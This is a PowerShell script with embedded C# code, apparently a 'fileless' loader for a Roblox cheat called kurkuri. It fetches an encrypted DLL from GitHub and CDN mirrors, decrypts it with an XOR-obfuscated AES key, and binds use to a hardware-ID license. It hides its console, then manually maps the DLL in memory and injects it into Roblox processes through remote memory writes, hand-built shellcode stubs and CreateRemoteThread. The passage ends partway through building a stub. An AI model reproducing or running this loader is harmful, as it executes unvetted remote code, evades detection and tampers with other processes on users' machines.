$TestMap = $false
$NoElev = $false
$LocalPayload = ''
$PayloadUrl = 'https://raw.githubusercontent.com/b9xr/kurkuri/main/payload.enc'
$LicUrl = 'https://raw.githubusercontent.com/b9xr/kurkuri/main/lic.json'
$Key = ''
$LoaderRev = 'kurkuri-rev-20261229-022616'
$WatchSecs = 300
for ($ai = 0; $ai -lt $args.Count; $ai++) {
    $tok = [string]$args[$ai]
    $next = ''
    if ($ai + 1 -lt $args.Count) { $next = [string]$args[$ai + 1] }
    switch -Regex ($tok) {
        '^-TestMap$' { $TestMap = $true; continue }
        '^-NoElev$' { $NoElev = $true; continue }
        '^-LocalPayload$' { $LocalPayload = $next; $ai++; continue }
        '^-PayloadUrl$' { $PayloadUrl = $next; $ai++; continue }
        '^-LicUrl$' { $LicUrl = $next; $ai++; continue }
        '^-Key$' { $Key = $next; $ai++; continue }
        '^-WatchSecs$' { try { $WatchSecs = [int]$next } catch { }; $ai++; continue }
        '^-ScriptUrl$' { $script:ScriptUrl = $next; $ai++; continue }
        '^-Scrub$' { $script:ScrubOnly = $true; continue }
    }
}

$ErrorActionPreference = 'Stop'
[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12

if (-not $script:ScriptUrl) { $script:ScriptUrl = 'https://raw.githubusercontent.com/b9xr/kurkuri/main/kurkuri.ps1' }
$PayloadKeyObf = 'utdu2RHChEEWUrzaFlut58FN5HLB6diYQvDg0y9cmWs='
$LocalFallback = 'C:\xi\xi\x64\Release\kurkuri_core.dll'
$Esc = [char]27
$script:Hwid = ''
$script:KeyHash = ''

function Rgb([string]$hex) {
    return @(
        [Convert]::ToInt32($hex.Substring(0, 2), 16),
        [Convert]::ToInt32($hex.Substring(2, 2), 16),
        [Convert]::ToInt32($hex.Substring(4, 2), 16)
    )
}

function Paint([string]$text, [string]$fg, [string]$bgHex = '') {
    $r, $g, $b = Rgb $fg
    $seq = "$Esc[38;2;$r;$g;$b"
    if ($bgHex) {
        $br, $bg, $bb = Rgb $bgHex
        $seq += "$Esc[48;2;$br;$bg;$bb"
    }
    return $seq + 'm' + $text + "$Esc[0m"
}

function Write-Ok([string]$m)   { Write-Host ((Paint '  [+] ' '7FA9EE') + (Paint $m 'C2CEE6')) }
function Write-Err([string]$m)  { Write-Host ((Paint '  [-] ' 'F38BA8') + (Paint $m 'F38BA8')) }
function Write-Info([string]$m) { Write-Host ((Paint '  [ ] ' '4D72B9') + (Paint $m '7186B3')) }

function Write-Banner {
    $art = @(
        '##   ## ##   ## ######  ##   ## ##   ## ######  #####',
        '##  ##  ##   ## ##   ## ##  ##  ##   ## ##   ##   #  ',
        '## ##   ##   ## ##   ## ## ##   ##   ## ##   ##   #  ',
        '####    ##   ## ######  ####    ##   ## ######    #  ',
        '## ##   ##   ## ##  ##  ## ##   ##   ## ##  ##    #  ',
        '##  ##  ##   ## ##   ## ##  ##  ##   ## ##   ##   #  ',
        '##   ##  ####   ##   ## ##   ##  ####   ##   ## #####'
    )
    $rows = @('8FB4F2', '7CA6EE', '6996E2', '5884D2', '4D72B9', '4266B0', '3C61A5')
    $bg = '0C1C3D'
    $block = [string][char]0x2588
    Write-Host ''
    for ($i = 0; $i -lt $art.Count; $i++) {
        $line = $art[$i].Replace('#', $block)
        Write-Host (Paint ('  ' + $line.PadRight(57)) $rows[$i] $bg)
    }
    Write-Host (Paint ('  ' + ('-' * 57)) '34538F' $bg)
    Write-Host (Paint '  fileless edition' '628FDB' $bg)
    Write-Host (Paint ('  ' + (' ' * 57)) '628FDB' $bg)
}

function Test-PeMagic([byte[]]$b) {
    if ($null -eq $b -or $b.Length -lt 0x200) { return $false }
    return ($b[0] -eq 0x4D -and $b[1] -eq 0x5A)
}

function Get-MirrorList([string]$url) {
    $out = New-Object System.Collections.Generic.List[string]
    $out.Add($url)
    $m = [regex]::Match($url, '^https?://raw\.githubusercontent\.com/([^/]+)/([^/]+)/([^/]+)/(.+)$')
    if ($m.Success) {
        $u = $m.Groups[1].Value
        $r = $m.Groups[2].Value
        $b = $m.Groups[3].Value
        $p = $m.Groups[4].Value
        $out.Add("https://github.com/$u/$r/raw/$b/$p")
        $out.Add("https://cdn.jsdelivr.net/gh/$u/$r@$b/$p")
        $out.Add("https://cdn.statically.io/gh/$u/$r/$b/$p")
    }
    return $out
}

function Get-WebBytes([string]$url) {
    $last = 'no response'
    foreach ($u in (Get-MirrorList $url)) {
        for ($try = 0; $try -lt 2; $try++) {
            try {
                $wc = New-Object System.Net.WebClient
                $wc.Headers.Add('User-Agent', 'kurkuri-fileless')
                $wc.Headers.Add('Cache-Control', 'no-cache')
                $stamp = '?t=' + [DateTimeOffset]::UtcNow.ToUnixTimeMilliseconds()
                try { return $wc.DownloadData($u + $stamp) } finally { $wc.Dispose() }
            } catch {
                $last = $_.Exception.Message
                Start-Sleep -Milliseconds 250
            }
        }
    }
    throw "download failed: $last"
}

function Get-WebString([string]$url) {
    $last = 'no response'
    foreach ($u in (Get-MirrorList $url)) {
        for ($try = 0; $try -lt 2; $try++) {
            try {
                $wc = New-Object System.Net.WebClient
                $wc.Headers.Add('User-Agent', 'kurkuri-fileless')
                $wc.Headers.Add('Cache-Control', 'no-cache')
                $stamp = '?t=' + [DateTimeOffset]::UtcNow.ToUnixTimeMilliseconds()
                try { return $wc.DownloadString($u + $stamp) } finally { $wc.Dispose() }
            } catch {
                $last = $_.Exception.Message
                Start-Sleep -Milliseconds 250
            }
        }
    }
    throw "download failed: $last"
}

function Get-Sha256Hex([string]$text, [string]$case = 'X2') {
    $sha = [System.Security.Cryptography.SHA256]::Create()
    try { $bytes = $sha.ComputeHash([Text.Encoding]::UTF8.GetBytes($text)) } finally { $sha.Dispose() }
    return -join ($bytes | ForEach-Object { $_.ToString($case) })
}

function Get-LocalHwid {
    $guid = ''
    try {
        $guid = [string](Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Cryptography' -ErrorAction Stop).MachineGuid
    } catch {
        throw 'cannot read MachineGuid'
    }
    $guid = $guid.Trim().ToLowerInvariant()
    if (-not $guid) { throw 'empty MachineGuid' }
    return (Get-Sha256Hex $guid 'X2')
}

function Get-License([string]$url) {
    $best = $null
    $bestUpdated = -1
    foreach ($u in (Get-MirrorList $url)) {
        for ($try = 0; $try -lt 2; $try++) {
            try {
                $wc = New-Object System.Net.WebClient
                $wc.Headers.Add('User-Agent', 'kurkuri-fileless')
                $wc.Headers.Add('Cache-Control', 'no-cache')
                $stamp = '?t=' + [DateTimeOffset]::UtcNow.ToUnixTimeMilliseconds()
                try { $raw = $wc.DownloadString($u + $stamp) } finally { $wc.Dispose() }
                $obj = $raw | ConvertFrom-Json
                if ($obj -and $obj.keys) {
                    $upd = [long]0
                    if ($null -ne $obj.updated) { try { $upd = [long]$obj.updated } catch { $upd = [long]0 } }
                    if ($null -eq $best -or $upd -gt $bestUpdated) { $best = $obj; $bestUpdated = $upd }
                    break
                }
            } catch {
                Start-Sleep -Milliseconds 250
            }
        }
    }
    return $best
}

function Get-KeyState([string]$hash, $lic) {
    if ($null -eq $lic -or $null -eq $lic.keys) { return 'unknown' }
    $prop = $lic.keys.PSObject.Properties[$hash]
    if (-not $prop) { return 'unknown' }
    $e = $prop.Value
    if ($e.revoked) { return 'revoked' }
    $bound = ''
    if ($e.hwid) { $bound = ([string]$e.hwid).Trim().ToUpperInvariant() }
    if ($bound -and $bound -ne $script:Hwid) { return 'hwid' }
    return 'ok'
}

function Test-KeyFormat([string]$k) {
    $t = ([string]$k).Trim()
    if (-not $t -or $t.Length -gt 256) { return $false }
    foreach ($ch in $t.ToCharArray()) { if ([int]$ch -lt 32) { return $false } }
    return $true
}

function Get-PayloadKey {
    $raw = [Convert]::FromBase64String($PayloadKeyObf)
    $out = New-Object byte[] $raw.Length
    for ($i = 0; $i -lt $raw.Length; $i++) { $out[$i] = [byte]($raw[$i] -bxor 0x5A) }
    return $out
}

function Decrypt-Payload([byte[]]$blob) {
    if ($blob.Length -lt 48) { throw 'payload is too small' }
    $key = Get-PayloadKey
    $iv = New-Object byte[] 16
    [Array]::Copy($blob, 0, $iv, 0, 16)
    $aes = New-Object System.Security.Cryptography.AesCryptoServiceProvider
    $aes.KeySize = 256
    $aes.Key = $key
    $aes.IV = $iv
    $aes.Mode = [System.Security.Cryptography.CipherMode]::CBC
    $aes.Padding = [System.Security.Cryptography.PaddingMode]::PKCS7
    $dec = $aes.CreateDecryptor()
    try {
        return $dec.TransformFinalBlock($blob, 16, $blob.Length - 16)
    } finally {
        $dec.Dispose()
        $aes.Dispose()
    }
}

function Get-PayloadBytes([string]$url) {
    if ($script:HostLocalPayload) {
        if (Test-Path -LiteralPath $script:HostLocalPayload -PathType Leaf) {
            return [IO.File]::ReadAllBytes($script:HostLocalPayload)
        }
        throw 'local payload not found'
    }
    try {
        return Get-WebBytes $url
    } catch {
        if (Test-Path -LiteralPath $LocalFallback -PathType Leaf) {
            return [IO.File]::ReadAllBytes($LocalFallback)
        }
        throw "payload download failed: $($_.Exception.Message)"
    }
}

$ShimSource = @'
using System;
using System.Runtime.InteropServices;
using System.Text;

namespace Kurkuri
{
    public static class Native
    {
        [DllImport("kernel32.dll")] static extern IntPtr GetStdHandle(int nStdHandle);
        [DllImport("kernel32.dll")] static extern bool GetConsoleMode(IntPtr h, out uint mode);
        [DllImport("kernel32.dll")] static extern bool SetConsoleMode(IntPtr h, uint mode);
        [DllImport("kernel32.dll")] static extern IntPtr GetConsoleWindow();
        [DllImport("user32.dll")] static extern bool ShowWindow(IntPtr h, int cmd);
        [DllImport("user32.dll", CharSet = CharSet.Unicode)] static extern IntPtr FindWindowW(string cls, string title);
        [DllImport("user32.dll")] static extern IntPtr GetShellWindow();
        [DllImport("user32.dll")] static extern uint GetWindowThreadProcessId(IntPtr h, out uint pid);
        [DllImport("kernel32.dll", CharSet = CharSet.Unicode, SetLastError = true)] static extern IntPtr OpenEventW(uint access, bool inherit, string name);
        [DllImport("kernel32.dll")] static extern uint WaitForSingleObject(IntPtr h, uint ms);
        [DllImport("kernel32.dll")] static extern bool CloseHandle(IntPtr h);

        public static void EnableVt()
        {
            try
            {
                IntPtr h = GetStdHandle(-11);
                uint m;
                if (h != IntPtr.Zero && h != new IntPtr(-1) && GetConsoleMode(h, out m)) SetConsoleMode(h, m | 4u);
                h = GetStdHandle(-12);
                if (h != IntPtr.Zero && h != new IntPtr(-1) && GetConsoleMode(h, out m)) SetConsoleMode(h, m | 4u);
            }
            catch { }
        }

        public static void Hide()
        {
            try
            {
                IntPtr h = GetConsoleWindow();
                if (h != IntPtr.Zero) ShowWindow(h, 0);
            }
            catch { }
        }

        public static bool IsAlive()
        {
            return FindWindowW("KurkuriMenu", null) != IntPtr.Zero || FindWindowW("KurkuriOverlay", null) != IntPtr.Zero;
        }

        public static uint ShellPid()
        {
            try
            {
                IntPtr w = GetShellWindow();
                if (w == IntPtr.Zero) return 0;
                uint p;
                GetWindowThreadProcessId(w, out p);
                return p;
            }
            catch { return 0; }
        }

        public static bool Live(uint pid)
        {
            try
            {
                IntPtr h = OpenEventW(0x00100001u, false, "Local\\KurkuriLive_" + pid);
                if (h == IntPtr.Zero) return false;
                bool on = WaitForSingleObject(h, 0) == 0;
                CloseHandle(h);
                return on;
            }
            catch { return false; }
        }

        public static bool WaitLive(uint pid, int ms)
        {
            int waited = 0;
            while (waited <= ms)
            {
                if (Live(pid)) return true;
                System.Threading.Thread.Sleep(120);
                waited += 120;
            }
            return false;
        }

        public static uint[] RobloxPids()
        {
            var list = new System.Collections.Generic.List<uint>();
            try
            {
                foreach (var p in System.Diagnostics.Process.GetProcessesByName("RobloxPlayerBeta"))
                {
                    try { list.Add((uint)p.Id); } catch { }
                }
            }
            catch { }
            return list.ToArray();
        }
    }

    public static class Core
    {
        const uint MEM_COMMIT = 0x1000, MEM_RESERVE = 0x2000, MEM_RELEASE = 0x8000;
        const uint PAGE_EXECUTE_READWRITE = 0x40, PAGE_EXECUTE_READ = 0x20, PAGE_READWRITE = 0x04, PAGE_READONLY = 0x02;

        [DllImport("kernel32.dll", SetLastError = true)] static extern IntPtr VirtualAlloc(IntPtr addr, UIntPtr size, uint type, uint protect);
        [DllImport("kernel32.dll", SetLastError = true)] static extern bool VirtualFree(IntPtr addr, UIntPtr size, uint type);
        [DllImport("kernel32.dll", SetLastError = true)] static extern bool VirtualProtect(IntPtr addr, UIntPtr size, uint newProtect, out uint oldProtect);
        [DllImport("kernel32.dll", SetLastError = true)] static extern IntPtr VirtualAllocEx(IntPtr h, IntPtr addr, UIntPtr size, uint type, uint protect);
        [DllImport("kernel32.dll", SetLastError = true)] static extern bool VirtualFreeEx(IntPtr h, IntPtr addr, UIntPtr size, uint type);
        [DllImport("kernel32.dll", SetLastError = true)] static extern bool VirtualProtectEx(IntPtr h, IntPtr addr, UIntPtr size, uint newProtect, out uint oldProtect);
        [DllImport("kernel32.dll", SetLastError = true)] static extern bool WriteProcessMemory(IntPtr h, IntPtr addr, byte[] buf, UIntPtr size, out UIntPtr written);
        [DllImport("kernel32.dll", SetLastError = true)] static extern bool ReadProcessMemory(IntPtr h, IntPtr addr, byte[] buf, UIntPtr size, out UIntPtr read);
        [DllImport("kernel32.dll", SetLastError = true)] static extern IntPtr OpenProcess(uint access, bool inherit, uint pid);
        [DllImport("kernel32.dll", SetLastError = true)] static extern IntPtr CreateRemoteThread(IntPtr h, IntPtr attr, UIntPtr stack, IntPtr start, IntPtr param, uint flags, out uint tid);
        [DllImport("kernel32.dll")] static extern uint WaitForSingleObject(IntPtr h, uint ms);
        [DllImport("kernel32.dll")] static extern bool GetExitCodeThread(IntPtr h, out uint code);
        [DllImport("kernel32.dll")] static extern bool CloseHandle(IntPtr h);
        [DllImport("kernel32.dll", CharSet = CharSet.Ansi, SetLastError = true)] static extern IntPtr LoadLibraryA(string name);
        [DllImport("kernel32.dll", CharSet = CharSet.Ansi, SetLastError = true)] static extern IntPtr GetProcAddress(IntPtr mod, string name);
        [DllImport("kernel32.dll", EntryPoint = "GetProcAddress", SetLastError = true)] static extern IntPtr GetProcAddressOrdinal(IntPtr mod, IntPtr ordinal);
        [DllImport("kernel32.dll")] static extern bool FlushInstructionCache(IntPtr proc, IntPtr addr, UIntPtr size);
        [DllImport("kernel32.dll")] static extern IntPtr GetCurrentProcess();
        [DllImport("kernel32.dll")] static extern bool RtlAddFunctionTable(IntPtr table, uint count, IntPtr baseAddr);

        [UnmanagedFunctionPointer(CallingConvention.StdCall)]
        delegate uint EntryFn(IntPtr hinst, uint reason, IntPtr reserved);

        static string ReadCStr(byte[] buf, int off)
        {
            int e = off;
            while (e < buf.Length && buf[e] != 0) e++;
            return Encoding.ASCII.GetString(buf, off, e - off);
        }

        static bool ResolveImports(byte[] img, int dirs)
        {
            uint impRva = BitConverter.ToUInt32(img, dirs + 8);
            uint impSize = BitConverter.ToUInt32(img, dirs + 12);
            if (impRva == 0 || impSize == 0) return true;
            int p = (int)impRva;
            for (int guard = 0; guard < 256; guard++)
            {
                uint oft = BitConverter.ToUInt32(img, p);
                uint nameRva = BitConverter.ToUInt32(img, p + 12);
                uint ft = BitConverter.ToUInt32(img, p + 16);
                if (nameRva == 0) break;
                string dll = ReadCStr(img, (int)nameRva);
                IntPtr mod = LoadLibraryA(dll);
                if (mod == IntPtr.Zero) return false;
                int t = (int)(oft != 0 ? oft : ft);
                int iat = (int)ft;
                for (int k = 0; k < 65536; k++)
                {
                    ulong val = BitConverter.ToUInt64(img, t);
                    if (val == 0) break;
                    IntPtr fn;
                    if ((val & 0x8000000000000000UL) != 0)
                    {
                        fn = GetProcAddressOrdinal(mod, new IntPtr((long)(val & 0xFFFF)));
                    }
                    else
                    {
                        string fnName = ReadCStr(img, (int)(val & 0x7FFFFFFF) + 2);
                        fn = GetProcAddress(mod, fnName);
                    }
                    if (fn == IntPtr.Zero) return false;
                    Buffer.BlockCopy(BitConverter.GetBytes(fn.ToInt64()), 0, img, iat, 8);
                    t += 8;
                    iat += 8;
                }
                p += 20;
            }
            return true;
        }

        static bool RemoteCall(IntPtr hp, long fn, long a1, long a2, long a3, out long result)
        {
            result = 0;
            IntPtr mem = VirtualAllocEx(hp, IntPtr.Zero, new UIntPtr(256), MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
            if (mem == IntPtr.Zero) return false;
            long slot = mem.ToInt64() + 128;
            byte[] stub = new byte[67];
            int o = 0;
            stub[o++] = 0x53;
            stub[o++] = 0x48; stub[o++] = 0x83; stub[o++] = 0xEC; stub[o++] = 0x20;
            stub[o++] = 0x48; stub[o++] = 0xB9; Buffer.BlockCopy(BitConverter.GetBytes(a1), 0, stub, o, 8); o += 8;
            stub[o++] = 0x48; stub[o++] = 0xBA; Buffer.BlockCopy(BitConverter.GetBytes(a2), 0, stub, o, 8); o += 8;
            stub[o++] = 0x49; stub[o++] = 0xB8; Buffer.BlockCopy(BitConverter.GetBytes(a3), 0, stub, o, 8); o += 8;
            stub[o++] = 0x48; stub[o++] = 0xBB; Buffer.BlockCopy(BitConverter.GetBytes(slot), 0, stub, o, 8); o += 8;
            stub[o++] = 0x48; stub[o++] = 0xB8; Buffer.BlockCopy(BitConverter.GetBytes(fn), 0, stub, o, 8); o += 8;
            stub[o++] = 0xFF; stub[o++] = 0xD0;
            stub[o++] = 0x48; stub[o++] = 0x89; stub[o++] = 0x03;
            stub[o++] = 0x48; stub[o++] = 0x83; stub[o++] = 0xC4; stub[o++] = 0x20;
            stub[o++] = 0x5B;
            stub[o++] = 0xC3;
            byte[] code = new byte[o];
            Buffer.BlockCopy(stub, 0, code, 0, o);
            bool ok = false;
            UIntPtr wr;
            if (WriteProcessMemory(hp, mem, code, new UIntPtr((uint)code.Length), out wr))
            {
                uint tid;
                IntPtr th = CreateRemoteThread(hp, IntPtr.Zero, UIntPtr.Zero, mem, IntPtr.Zero, 0, out tid);
                if (th != IntPtr.Zero)
                {
                    WaitForSingleObject(th, 15000);
                    CloseHandle(th);
                    byte[] rb = new byte[8];
                    UIntPtr rd;
                    if (ReadProcessMemory(hp, new IntPtr(slot), rb, new UIntPtr(8), out rd))
                    {
                        result = BitConverter.ToInt64(rb, 0);
                        ok = true;
                    }
                }
            }
            VirtualFreeEx(hp, mem, UIntPtr.Zero, MEM_RELEASE);
            return ok;
        }

        static long RemoteLoadLibrary(IntPtr hp, long loadLibA, string dll)
        {
            byte[] nameBytes = Encoding.ASCII.GetBytes(dll + "\0");
            IntPtr rm = VirtualAllocEx(hp, IntPtr.Zero, new UIntPtr((uint)nameBytes.Length), MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
            if (rm == IntPtr.Zero) return 0;
            UIntPtr wr;
            if (!WriteProcessMemory(hp, rm, nameBytes, new UIntPtr((uint)nameBytes.Length), out wr))
            {
                VirtualFreeEx(hp, rm, UIntPtr.Zero, MEM_RELEASE);
                return 0;
            }
            long res;
            bool ok = RemoteCall(hp, loadLibA, rm.ToInt64(), 0, 0, out res);
            VirtualFreeEx(hp, rm, UIntPtr.Zero, MEM_RELEASE);
            return ok ? res : 0;
        }

        static long StrPtr(IntPtr hp, string text)
        {
            byte[] b = Encoding.ASCII.GetBytes(text + "\0");
            IntPtr rm = VirtualAllocEx(hp, IntPtr.Zero, new UIntPtr((uint)b.Length), MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
            if (rm == IntPtr.Zero) return 0;
            UIntPtr wr;
            if (!WriteProcessMemory(hp, rm, b, new UIntPtr((uint)b.Length), out wr))
            {
                VirtualFreeEx(hp, rm, UIntPtr.Zero, MEM_RELEASE);
                return 0;
            }
            return rm.ToInt64();
        }

        static bool ResolveImportsRemote(byte[] img, int dirs, IntPtr hp, long loadLibA, long getProcA)
        {
            uint impRva = BitConverter.ToUInt32(img, dirs + 8);
            uint impSize = BitConverter.ToUInt32(img, dirs + 12);
            if (impRva == 0 || impSize == 0) return true;
            int p = (int)impRva;
            for (int guard = 0; guard < 256; guard++)
            {
                uint oft = BitConverter.ToUInt32(img, p);
                uint nameRva = BitConverter.ToUInt32(img, p + 12);
                uint ft = BitConverter.ToUInt32(img, p + 16);
                if (nameRva == 0) break;
                string dll = ReadCStr(img, (int)nameRva);
                long remoteMod;
                if (dll.StartsWith("api-ms-win-", StringComparison.OrdinalIgnoreCase))
                {
                    IntPtr lm = LoadLibraryA(dll);
                    if (lm == IntPtr.Zero) return false;
                    remoteMod = lm.ToInt64();
                }
                else
                {
                    remoteMod = RemoteLoadLibrary(hp, loadLibA, dll);
                    if (remoteMod == 0) return false;
                }
                int t = (int)(oft != 0 ? oft : ft);
                int iat = (int)ft;
                for (int k = 0; k < 65536; k++)
                {
                    ulong val = BitConverter.ToUInt64(img, t);
                    if (val == 0) break;
                    long fn;
                    if ((val & 0x8000000000000000UL) != 0)
                    {
                        string en = "#" + (val & 0xFFFF).ToString();
                        long sp = StrPtr(hp, en);
                        long res = 0;
                        bool ok = sp != 0 && RemoteCall(hp, getProcA, remoteMod, sp, 0, out res);
                        if (sp != 0) VirtualFreeEx(hp, new IntPtr(sp), UIntPtr.Zero, MEM_RELEASE);
                        if (!ok || res == 0) return false;
                        fn = res;
                    }
                    else
                    {
                        string fnName = ReadCStr(img, (int)(val & 0x7FFFFFFF) + 2);
                        long sp = StrPtr(hp, fnName);
                        long res = 0;
                        bool ok = sp != 0 && RemoteCall(hp, getProcA, remoteMod, sp, 0, out res);
                        if (sp != 0) VirtualFreeEx(hp, new IntPtr(sp), UIntPtr.Zero, MEM_RELEASE);
                        if (!ok || res == 0) return false;
                        fn = res;
                    }
                    Buffer.BlockCopy(BitConverter.GetBytes(fn), 0, img, iat, 8);
                    t += 8;
                    iat += 8;
                }
                p += 20;
            }
            return true;
        }

        static void Relocate(byte[] img, int dirs, long delta)
        {
            if (delta == 0) return;
            uint relRva = BitConverter.ToUInt32(img, dirs + 5 * 8);
            uint relSz = BitConverter.ToUInt32(img, dirs + 5 * 8 + 4);
            if (relRva == 0 || relSz == 0) return;
            int p = (int)relRva;
            int end = Math.Min(img.Length, p + (int)relSz);
            while (p + 8 <= end)
            {
                uint pageRva = BitConverter.ToUInt32(img, p);
                uint blockSize = BitConverter.ToUInt32(img, p + 4);
                if (blockSize < 8) break;
                int cnt = ((int)blockSize - 8) / 2;
                for (int i = 0; i < cnt; i++)
                {
                    int at = p + 8 + i * 2;
                    if (at + 2 > end) break;
                    ushort e = BitConverter.ToUInt16(img, at);
                    int type = e >> 12;
                    int off = e & 0xFFF;
                    int where = (int)pageRva + off;
                    if (type == 10 && where + 8 <= img.Length)
                    {
                        long v = BitConverter.ToInt64(img, where) + delta;
                        Buffer.BlockCopy(BitConverter.GetBytes(v), 0, img, where, 8);
                    }
                    else if (type == 3 && where + 4 <= img.Length)
                    {
                        int v = unchecked(BitConverter.ToInt32(img, where) + (int)delta);
                        Buffer.BlockCopy(BitConverter.GetBytes(v), 0, img, where, 4);
                    }
                }
                p += (int)blockSize;
            }
        }

        static bool BuildImage(byte[] pe, out byte[] img, out int dirs, out int nsec, out int secs, out uint entryRva, out ulong imageBase, out uint sizeOfImage, out uint sizeOfHeaders)
        {
            img = null; dirs = 0; nsec = 0; secs = 0; entryRva = 0; imageBase = 0; sizeOfImage = 0; sizeOfHeaders = 0;
            if (pe == null || pe.Length < 0x200) return false;
            if (pe[0] != 0x4D || pe[1] != 0x5A) return false;
            int lfanew = BitConverter.ToInt32(pe, 0x3C);
            if (lfanew <= 0 || lfanew + 0x108 > pe.Length) return false;
            if (BitConverter.ToUInt32(pe, lfanew) != 0x00004550) return false;
            int coff = lfanew + 4;
            int machine = BitConverter.ToUInt16(pe, coff);
            nsec = BitConverter.ToUInt16(pe, coff + 2);
            int optSize = BitConverter.ToUInt16(pe, coff + 16);
            int opt = coff + 20;
            if (machine != 0x8664 || BitConverter.ToUInt16(pe, opt) != 0x20B) return false;
            entryRva = BitConverter.ToUInt32(pe, opt + 0x10);
            imageBase = BitConverter.ToUInt64(pe, opt + 0x18);
            sizeOfImage = BitConverter.ToUInt32(pe, opt + 0x38);
            sizeOfHeaders = BitConverter.ToUInt32(pe, opt + 0x3C);
            dirs = opt + 0x70;
            if (sizeOfImage < 0x1000 || sizeOfImage > 0x20000000) return false;
            if (sizeOfHeaders == 0 || sizeOfHeaders > pe.Length || sizeOfHeaders > sizeOfImage) return false;

            img = new byte[sizeOfImage];
            Buffer.BlockCopy(pe, 0, img, 0, (int)sizeOfHeaders);
            secs = opt + optSize;
            for (int i = 0; i < nsec; i++)
            {
                int s = secs + i * 40;
                uint va = BitConverter.ToUInt32(pe, s + 12);
                uint rsize = BitConverter.ToUInt32(pe, s + 16);
                uint rptr = BitConverter.ToUInt32(pe, s + 20);
                if (rsize == 0) continue;
                if (rptr + rsize > pe.Length || va + rsize > sizeOfImage) continue;
                Buffer.BlockCopy(pe, (int)rptr, img, (int)va, (int)rsize);
            }
            return true;
        }

        static uint SectionProt(byte[] img, int s)
        {
            uint ch = BitConverter.ToUInt32(img, s + 36);
            return (ch & 0x20000000) != 0
                ? ((ch & 0x80000000) != 0 ? PAGE_EXECUTE_READWRITE : PAGE_EXECUTE_READ)
                : ((ch & 0x80000000) != 0 ? PAGE_READWRITE : PAGE_READONLY);
        }

        public static long Map(byte[] pe)
        {
            byte[] img; int dirs, nsec, secs; uint entryRva, sizeOfImage, sizeOfHeaders; ulong imageBase;
            if (!BuildImage(pe, out img, out dirs, out nsec, out secs, out entryRva, out imageBase, out sizeOfImage, out sizeOfHeaders)) return 0;

            IntPtr alloc = VirtualAlloc(new IntPtr(unchecked((long)imageBase)), new UIntPtr(sizeOfImage), MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
            if (alloc == IntPtr.Zero) alloc = VirtualAlloc(IntPtr.Zero, new UIntPtr(sizeOfImage), MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
            if (alloc == IntPtr.Zero) return 0;

            long delta = alloc.ToInt64() - unchecked((long)imageBase);
            Relocate(img, dirs, delta);
            if (!ResolveImports(img, dirs))
            {
                VirtualFree(alloc, UIntPtr.Zero, MEM_RELEASE);
                return 0;
            }
            Marshal.Copy(img, 0, alloc, img.Length);

            for (int i = 0; i < nsec; i++)
            {
                int s = secs + i * 40;
                uint va = BitConverter.ToUInt32(img, s + 12);
                uint vsize = BitConverter.ToUInt32(img, s + 8);
                if (vsize == 0) continue;
                uint old;
                VirtualProtect(new IntPtr(alloc.ToInt64() + (long)va), new UIntPtr(vsize), SectionProt(img, s), out old);
            }

            uint exRva = BitConverter.ToUInt32(img, dirs + 3 * 8);
            uint exSz = BitConverter.ToUInt32(img, dirs + 3 * 8 + 4);
            if (exRva != 0 && exSz != 0)
                RtlAddFunctionTable(new IntPtr(alloc.ToInt64() + (long)exRva), exSz / 12, alloc);

            FlushInstructionCache(GetCurrentProcess(), alloc, new UIntPtr(sizeOfImage));

            IntPtr entry = new IntPtr(alloc.ToInt64() + (long)entryRva);
            EntryFn fn = (EntryFn)Marshal.GetDelegateForFunctionPointer(entry, typeof(EntryFn));
            uint ok = 0;
            try { ok = fn(alloc, 1, IntPtr.Zero); }
            catch { ok = 0; }
            if (ok == 0) return 0;
            return alloc.ToInt64();
        }

        public static bool Inject(uint pid, byte[] pe)
        {
            if (pid == 0) return false;
            IntPtr hp = OpenProcess(0x001F0FFF, false, pid);
            if (hp == IntPtr.Zero) return false;
            bool ok = false;
            try
            {
                byte[] img; int dirs, nsec, secs; uint entryRva, sizeOfImage, sizeOfHeaders; ulong imageBase;
                if (!BuildImage(pe, out img, out dirs, out nsec, out secs, out entryRva, out imageBase, out sizeOfImage, out sizeOfHeaders)) return false;

                IntPtr k32 = LoadLibraryA("kernel32.dll");
                long loadLibA = GetProcAddress(k32, "LoadLibraryA").ToInt64();
                long getProcA = GetProcAddress(k32, "GetProcAddress").ToInt64();
                long addTable = 0;
                IntPtr rtl = GetProcAddress(k32, "RtlAddFunctionTable");
                if (rtl != IntPtr.Zero) addTable = rtl.ToInt64();

                IntPtr alloc = VirtualAllocEx(hp, new IntPtr(unchecked((long)imageBase)), new UIntPtr(sizeOfImage), MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
                if (alloc == IntPtr.Zero) alloc = VirtualAllocEx(hp, IntPtr.Zero, new UIntPtr(sizeOfImage), MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
                if (alloc == IntPtr.Zero) return false;
                long baseAddr = alloc.ToInt64();

                Relocate(img, dirs, baseAddr - unchecked((long)imageBase));
                if (!ResolveImportsRemote(img, dirs, hp, loadLibA, getProcA))
                {
                    VirtualFreeEx(hp, alloc, UIntPtr.Zero, MEM_RELEASE);
                    return false;
                }
                UIntPtr wr;
                if (!WriteProcessMemory(hp, alloc, img, new UIntPtr(sizeOfImage), out wr))
                {
                    VirtualFreeEx(hp, alloc, UIntPtr.Zero, MEM_RELEASE);
                    return false;
                }
                for (int i = 0; i < nsec; i++)
                {
                    int s = secs + i * 40;
                    uint va = BitConverter.ToUInt32(img, s + 12);
                    uint vsize = BitConverter.ToUInt32(img, s + 8);
                    if (vsize == 0) continue;
                    uint old;
                    VirtualProtectEx(hp, new IntPtr(baseAddr + (long)va), new UIntPtr(vsize), SectionProt(img, s), out old);
                }
                uint exRva = BitConverter.ToUInt32(img, dirs + 3 * 8);
                uint exSz = BitConverter.ToUInt32(img, dirs + 3 * 8 + 4);
                if (addTable != 0 && exRva != 0 && exSz != 0)
                {
                    long res;
                    RemoteCall(hp, addTable, baseAddr + (long)exRva, exSz / 12, baseAddr, out res);
                }
                byte[] stub = new byte[39];
                int so = 0;
                stub[so++] = 0x48; stub[so++] = 0x83; stub[so++] = 0xEC; stub[so++] = 0x28;
